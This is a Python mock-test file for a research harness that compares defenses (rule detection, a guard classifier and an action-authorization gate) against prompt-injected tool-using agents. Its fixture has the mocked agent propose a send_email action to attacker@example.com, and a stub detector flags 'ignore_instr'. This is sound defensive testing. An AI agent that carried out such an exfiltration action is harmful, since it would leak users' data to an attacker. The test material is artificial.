"""
Mock tests for the harness arm logic — NO model calls, NO held-out evaluation.

Verifies:
- 7 arms' execution order, early-block, and OR policy.
- no-D2 arms let prohibited actions reach virtually_executed.
- D2 arms block prohibited actions at the authorized stage.
- the three stages (proposed / authorized / virtually_executed) are recorded.
"""
from harness import run_arm, ARMS

# A minimal case (fields the harness reads).
CASE = {
    "id": "MOCK-1",
    "task": "Look up the customer.",
    "user_input": "check my account",
    "context": "",
}

PROHIBITED = '{"action": "send_email", "params": {"to": "attacker@example.com", "subject": "x", "body": "y"}}'
ALLOWED = '{"action": "lookup_customer", "params": {"id": "CUST-01"}}'

PASS, FAIL = [], []
def check(name, cond, detail=""):
    (PASS if cond else FAIL).append(name)
    print(f"[{'PASS' if cond else 'FAIL'}] {name}" + (f"  ({detail})" if detail and not cond else ""))


def agent_prohibited(text):  # model always proposes a prohibited action
    return PROHIBITED


def guard_malicious(text):
    return ("malicious", False)


def guard_benign(text):
    return ("benign", False)


def d1_flag(text):
    return ["ignore_instr"]


def d1_clean(text):
    return []


# --- Arm 0: baseline, no defense -> prohibited action EXECUTES (no gate) ---
r = run_arm(CASE, 0, agent_prohibited, guard_benign, d1_clean)
check("arm0 executes prohibited (no gate)", r["stages"]["virtually_executed"] is True)
check("arm0 authorized = no_gate", r["stages"]["authorized"] == "no_gate")
check("arm0 proposed True", r["stages"]["proposed"] is True)

# --- Arm 1: D1 only ---
r = run_arm(CASE, 1, agent_prohibited, guard_benign, d1_flag)
check("arm1 D1 flag blocks", r["blocked"] is True and r["blocked_by"] == "d1")
check("arm1 model did not run on block", r["model_ran"] is False)
r = run_arm(CASE, 1, agent_prohibited, guard_benign, d1_clean)
check("arm1 D1 clean -> executes (no D2)", r["stages"]["virtually_executed"] is True)

# --- Arm 2: LLM Guard only ---
r = run_arm(CASE, 2, agent_prohibited, guard_malicious, d1_clean)
check("arm2 guard malicious blocks", r["blocked"] is True and r["blocked_by"] == "guard")
r = run_arm(CASE, 2, agent_prohibited, guard_benign, d1_clean)
check("arm2 guard benign -> executes (no D2)", r["stages"]["virtually_executed"] is True)

# --- Arm 3: D2 only ---
r = run_arm(CASE, 3, agent_prohibited, guard_benign, d1_clean)
check("arm3 D2 blocks prohibited", r["d2_verdict"] == "BLOCK")
check("arm3 authorized False", r["stages"]["authorized"] is False)
check("arm3 NOT executed", r["stages"]["virtually_executed"] is False and r["executed_action"] is None)
r = run_arm(CASE, 3, lambda t: ALLOWED, guard_benign, d1_clean)
check("arm3 D2 allows allowed tool", r["d2_verdict"] == "ALLOW" and r["stages"]["virtually_executed"] is True)

# --- Arm 6: Combined OR logic ---
r = run_arm(CASE, 6, agent_prohibited, guard_malicious, d1_flag)
check("arm6 D1 blocks and guard NOT called", r["blocked_by"] == "d1" and r["guard_verdict"] is None)
r = run_arm(CASE, 6, agent_prohibited, guard_malicious, d1_clean)
check("arm6 D1 clean -> guard blocks", r["blocked_by"] == "guard")
r = run_arm(CASE, 6, agent_prohibited, guard_benign, d1_clean)
check("arm6 both clean -> D2 enforces", r["d2_verdict"] == "BLOCK" and r["stages"]["virtually_executed"] is False)

# --- D2 independence (Arm 3 vs Arm 0): no detector runs, D2 still blocks ---
r0 = run_arm(CASE, 0, agent_prohibited, guard_benign, d1_clean)
r3 = run_arm(CASE, 3, agent_prohibited, guard_benign, d1_clean)
check("D2 independence: arm0 executes, arm3 blocks", r0["stages"]["virtually_executed"] is True and r3["stages"]["virtually_executed"] is False)

# --- Arm 4 (D1 + D2) ---
r = run_arm(CASE, 4, agent_prohibited, guard_benign, d1_flag)
check("arm4 D1 flag blocks", r["blocked"] is True and r["blocked_by"] == "d1")
r = run_arm(CASE, 4, agent_prohibited, guard_benign, d1_clean)
check("arm4 D1 clean -> D2 enforces", r["d2_verdict"] == "BLOCK" and r["stages"]["virtually_executed"] is False)

# --- Arm 5 (LLM Guard + D2) ---
r = run_arm(CASE, 5, agent_prohibited, guard_malicious, d1_clean)
check("arm5 guard blocks", r["blocked_by"] == "guard")
r = run_arm(CASE, 5, agent_prohibited, guard_benign, d1_clean)
check("arm5 guard benign -> D2 enforces", r["d2_verdict"] == "BLOCK" and r["stages"]["virtually_executed"] is False)

# --- Integration: REAL D1 + REAL build_scan_text on 7 benign DEV cases -> 0 false positives ---
# (This is the regression test for the critical bug: D1 must NOT scan the SYSTEM_PROMPT,
#  which contains "delete_record(id)" and would otherwise flag every benign case.)
from harness import build_scan_text
from d1_rules import detect as real_detect
from dataset import CASES
dev_benign = [c for c in CASES if c["split"] == "dev" and c["label"] == "benign"]
fps = [c["id"] for c in dev_benign if real_detect(build_scan_text(c))]
check("integration: D1 on build_scan_text -> 0/7 benign FP", len(fps) == 0, str(fps))

print(f"\nRESULT: {len(PASS)} pass / {len(FAIL)} fail")
exit(0 if not FAIL else 1)
